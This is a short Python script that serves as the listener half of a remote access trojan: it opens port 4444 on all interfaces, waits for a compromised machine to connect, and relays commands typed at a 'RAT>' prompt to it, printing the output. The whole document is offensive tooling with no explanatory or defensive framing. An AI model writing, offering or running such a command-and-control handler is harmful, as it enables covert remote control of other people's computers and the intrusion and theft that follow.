import socket

HOST = '0.0.0.0'
PORT = 4444

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.bind((HOST, PORT))
server.listen(1)

print("[*] Waiting for incoming connection...")
client_socket, addr = server.accept()
print(f"[*] Connected from {addr}")

while True:
    cmd = input("RAT> ")
    if cmd.strip() == "":
        continue
    client_socket.send(cmd.encode())
    if cmd == "exit":
        break
    try:
        result = client_socket.recv(4096)
        print(result.decode())
    except:
        print("Error receiving data.")

client_socket.close()
server.close()
